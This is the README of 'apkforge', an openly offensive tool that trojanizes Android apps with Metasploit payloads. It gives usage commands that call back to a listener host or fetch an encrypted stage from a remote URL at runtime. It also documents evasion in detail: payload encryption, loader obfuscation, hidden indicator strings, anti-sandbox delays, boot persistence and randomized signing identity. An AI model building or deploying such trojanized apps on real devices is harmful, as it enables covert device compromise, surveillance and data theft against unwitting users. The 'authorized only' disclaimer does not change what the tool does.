# apkforge

<p align="center"><img src="assets/logo-banner.png" alt="apkforge" width="720"></p>

Takes an Android APK, drops a Metasploit payload into it, rebuilds and signs it, and checks the result. There are two ways it does this: `inline` copies the payload smali straight into the dex, and `encrypted` seals the payload into an opaque blob so no payload class or string ends up in the APK.

Comes as a CLI and a PyQt6 GUI. Both call the same `cli.main(argv)` — the GUI doesn't have its own copy of the pipeline.

**For authorized penetration tests and red-team engagements only.** Every command that builds or signs needs `--authorized`; `--dry-run` only prints a plan. See [SECURITY.md](SECURITY.md).

---

## Install

Python 3.9+.

```bash
git clone <your-repo-url> apkforge
cd apkforge
pip install -r requirements.txt
```

That installs all Python packages: `cryptography`, `PyQt6`, and `pytest`.

You also need a handful of external tools: `java`, `apktool`, `aapt`, `zipalign`, `msfvenom`, and `apksigner` (or `jarsigner`). The encrypted pipeline additionally needs `javac`, an Android `android.jar`, and `d8.jar` from build-tools. Run `apkforge doctor` to see what's present and what's missing — it prints paths, versions, and install hints.

Details per platform: [docs/INSTALLATION.md](docs/INSTALLATION.md).

---

## Usage

Inline, the original workflow:

```bash
apkforge inject -a app.apk --lhost 10.0.0.5 --lport 4444 \
  -o app-forged.apk --authorized
```

Stealth, with an encrypted blob, obfuscated loader, boot persistence and sandbox checks:

```bash
apkforge inject -a app.apk --lhost 10.0.0.5 --lport 4444 \
  -o app-forged.apk --stealth --persist --authorized
```

Fully staged — no payload in the APK at all, fetched over HTTPS at runtime:

```bash
apkforge inject -a app.apk --lhost 10.0.0.5 --lport 4444 \
  -o app-forged.apk --stage-mode encrypted --persist \
  --stage-url https://cdn.example.net/upd/v2.bin \
  --stage-pin "$(openssl x509 -in server.pem -outform der | sha256sum | cut -d' ' -f1)" \
  --no-native-libs --authorized
# host app-forged.stage.bin at that URL
```

Want to see the plan before anything runs:

```bash
apkforge inject -a app.apk --lhost 10.0.0.5 --stealth --dry-run
```

Then, on the finished artifact:

```bash
apkforge verify -a app-forged.apk --package com.example.app --ioc metasploit
apkforge handler --lhost 10.0.0.5 --lport 4444 --out handler.rc
```

Every flag is documented in [docs/CLI_REFERENCE.md](docs/CLI_REFERENCE.md).

What a successful build prints at the end:

```
  [ok] Loader service declared out-of-process
  [ok] Boot receiver declared

result: SUCCESS
[+] trojanized APK: app-forged.apk
[+] stage blob: app-forged.stage.bin
stage key written to app-forged.stage.bin.key (mode 0600)
[+] handler script: app-forged.handler.rc
[+] run report: app-forged.report.json
```

Exit codes: `0` ok, `2` no authorization, `3` missing tool, `4` bad input, `5` payload generation failed, `6` decode/rebuild failed, `7` signing/verification failed, `1` unexpected (set `APKFORGE_DEBUG=1` for a traceback).

---

## GUI

```bash
python3 -m apkforge.designed_app
```

No `--gui` flag; it launches as a module. Three tabs: **Workshop** for decoding and editing a folder, **Forge** for building, and **Process Log** for the CLI output. The Forge tab has sub-pages for the build, handler, manifest, smali search, inspector, signing, and doctor.

The editor has syntax highlighting for smali, json, xml and java, plus save/undo/redo, compare (on-disk vs edited diff), and beautify. Broken smali is caught before it reaches apktool. If a required tool is missing at startup, the window shows a warning and jumps to the Doctor tab.

Settings save to `~/.apkforge/gui-prefs.json` with File → Save settings (Ctrl+S). Passwords are never saved.

More detail: [docs/GUI_GUIDE.md](docs/GUI_GUIDE.md).

---

## What the encrypted pipeline actually does

The payload dex is sealed with AES-256-GCM into `assets/<random>/<random>.bin`. The key is random per build, split across two int arrays, and tied to the host package name — one array on its own is useless. The loader decrypts in memory, writes the dex to `getCodeCacheDir()` just long enough for `DexClassLoader` to open it, then deletes it.

The loader itself is compiled Java run through R8 with `-repackageclasses`. Class and method names change every build. Asset paths, stage URLs and the sandbox-detection needles all go into a ciphertext string table. On a real build, `strings` over every dex returns zero hits for `metasploit`, `frida`, `xposed`, `magisk`, `goldfish`, `qemu`, `test-keys`, the asset path and the C2 host.

Four anti-sandbox checks (emulator, debugger, hooks, root) with three policies: `delay` (default — stall 6h + jitter, then continue), `abort`, `off`. If `--persist` is set, a boot receiver declares `BOOT_COMPLETED`, `QUICKBOOT_POWERON` and `MY_PACKAGE_REPLACED` in a random `android:process`. `LOCKED_BOOT_COMPLETED` is left out on purpose — credential-encrypted storage doesn't exist before the first unlock.

With `--stage-url`, the blob is fetched over HTTPS with a pinned leaf cert and jittered retries. Without `--stage-embed`, nothing is shipped in the APK.

Artifacts change too: the `com.metasploit.stage` package and `PayloadService` class are gone, the signer DN is derived from the app name, `android:debuggable` is forced off, and zip timestamps are rewritten to a fixed epoch. `--strict-ioc` fails the build if a known payload string survives anywhere in the smali.

A deeper walkthrough is in [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md).

---

## What it can't do

Worth being blunt about this stuff:

- Play Protect and Play Integrity are server-side. Repackaging doesn't bypass them.
- `DexClassLoader` is itself a detection signal for hardened apps and runtime EDR.
- If the target checks its own signing certificate, it will refuse to run after repackaging. Patch that check separately.
- The signing identity changes, so the original app has to be uninstalled first. That destroys its data.
- `lib/*.so` is the loudest static signature when copied. `--no-native-libs` needs another way to deliver meterpreter's native stage, otherwise meterpreter won't start.
- Anti-sandbox is pattern matching. A purpose-built analysis environment beats all of it. It raises the cost, nothing more.
- Split APKs (`.apks`, `.aab`) aren't supported. Pass the base APK.

There's one detection-side finding we deliberately left alone: `META-INF/APKFORGE.RSA` — the v1 signature block named after the default keystore alias — still ships in every build. Renaming the alias would be attribution hiding, so it stays as a finding for defenders.

---

## Tests

```bash
QT_QPA_PLATFORM=offscreen python3 -m pytest -q
```

Currently 163 passed, 1 skipped. No device or real APK needed. Two of the deeper tests compile the generated loader Java against stubs and run it on the JVM, so a broken template fails here instead of on an engagement. Persistence has its own suite in `tests/test_persistence.py`, including a real build that decodes the output and checks the boot receiver in the shipped manifest.

Integration tests need `APKFORGE_TEST_APK` and the SDK jars:

```bash
export APKFORGE_TEST_APK=/path/to/test.apk
export APKFORGE_ANDROID_JAR=$ANDROID_HOME/platforms/android-33/android.jar
export APKFORGE_D8_JAR=$ANDROID_HOME/build-tools/33.0.2/lib/d8.jar
pytest -m integration -v
```

---

## Layout

```
apkforge/
  cli.py            argparse subcommands, pipelines, exit codes
  designed_app.py   PyQt6 entry point
  simple_app.py     Workshop tab, editor, compare, beautify
  highlight.py      syntax highlighter
  tabs/             Forge, Doctor, Handler, Smali, Workspace
  config.py         defaults and paths
  doctor.py         dependency probing
  payload.py        msfvenom wrapper
  apk.py            apktool / aapt / zipalign wrappers
  manifest.py       permissions, launchable activity, service + receiver
  smali.py          hook injection
  sign.py           keystore generation, apksigner / jarsigner
  verify.py         post-build checks
  crypto.py         AES-256-GCM sealing
  evasion.py        anti-sandbox, identity randomization, IOC scan
  java_templates.py loader Java sources
  loader.py         compile -> R8 -> dex, mapping parsing
  stage.py          sealed assets, staged delivery
tests/
docs/
assets/             logo and banner
```

---

## Interface, tab by tab

Launch the GUI with `python3 -m apkforge.designed_app` (no `--gui` flag). It uses a black theme: ordinary cards, tabs, buttons and inputs carry a subtle dark-grey hairline, while bright white marks the active tab, the focused field and the main panel edge. Status text (green/amber/red) and the syntax highlighter stay legible against the dark surface.

There are three top-level tabs — **Workshop**, **Forge** and **Process Log**. Forge holds seven sub-tabs. Each is shown below, in the order you'll meet them.

### Forge → Build

![Forge Build tab](docs/images/01-forge-build.png)

The main workspace — target, payload, stealth and signing on one page, in four sections. **1 · Target APK** picks the input and output paths. **2 · Payload** sets the listener host/port, payload type and permissions. **3 · Stealth & Delivery** chooses Inline or Stealth; required fields are labelled and advanced ones sit under "Fine-tuning". **4 · Signing & Output** selects a managed or supplied keystore. Tick the authorization box, then **Dry run** to preview or **BUILD APK** to run.

### Forge → Doctor

![Doctor tab](docs/images/02-forge-doctor.png)

Lists every external tool — `java`, `apktool`, `aapt`, `d8`, `zipalign`, `apksigner`, `msfvenom` — with its path, version and install hint. If a build fails on a missing dependency, this is where to look first. The window also jumps here automatically when a required tool is absent at startup.

### Forge → Handler

![Handler tab](docs/images/03-forge-handler.png)

Generates a matching `msfconsole` resource script from your LHOST/LPORT and payload, and copies the launch command. Use it to start the listener that the forged APK calls back to.

### Forge → Manifest

![Manifest tab](docs/images/04-forge-manifest.png)

Edit permissions on a decoded folder without touching the editor. Filter the list, see a running count, and get a warning when a dangerous permission is added. Changes are written to `AndroidManifest.xml` immediately.

### Forge → Smali

![Smali tab](docs/images/05-forge-smali.png)

Search every `*.smali` file in the decoded tree for a string, with a result count and a cap. Double-click a hit to open it in the Workshop editor; copy the selected line or beautify all matches.

### Forge → Inspector

![Inspector tab](docs/images/06-forge-inspector.png)

Runs the post-build checks on a finished APK and shows them as a table with a pass/fail summary. Filter to failures only, or export the results for a report.

### Forge → Signing

![Signing tab](docs/images/07-forge-signing.png)

Sign an existing APK with a managed or supplied keystore — the `apkforge sign` command in GUI form, for when you already have an artifact you just need to sign.

### Workshop

![Workshop tab](docs/images/08-workshop.png)

Decompile an APK with **Decompile APK**, or open an already-decoded folder. The file tree is on the left; the full-height editor on the right has line numbers and syntax highlighting for smali, JSON, XML and Java (note the `XML` badge). **Save** (Ctrl+S), **Undo**, **Redo**, **Compare** (on-disk vs edited diff) and **Beautify** are all here. Broken smali is caught before it reaches apktool, and **Rebuild & Sign APK** repacks the folder through the same CLI pipeline.

### Process Log

![Process Log tab](docs/images/09-process-log.png)

Every line the CLI prints, in one monochrome stream — useful for seeing exactly what a build did, step by step.

All nine screenshots are in [docs/images/](docs/images/). For a full explanation of every field and option, see the [Full User Guide](docs/FULL_GUIDE.md) and the [GUI guide](docs/GUI_GUIDE.md).


## Docs

- **[Full User Guide](docs/FULL_GUIDE.md)** — illustrated walkthrough, all tabs, every option
- [Installation](docs/INSTALLATION.md)
- [CLI reference](docs/CLI_REFERENCE.md)
- [GUI guide](docs/GUI_GUIDE.md)
- [Architecture](docs/ARCHITECTURE.md)
- [Troubleshooting](docs/TROUBLESHOOTING.md)
- [Design document](DESIGN.md)
- [Changelog](CHANGELOG.md)
- [Security policy](SECURITY.md)
- [Contributing](CONTRIBUTING.md)

MIT licensed — see [LICENSE](LICENSE).
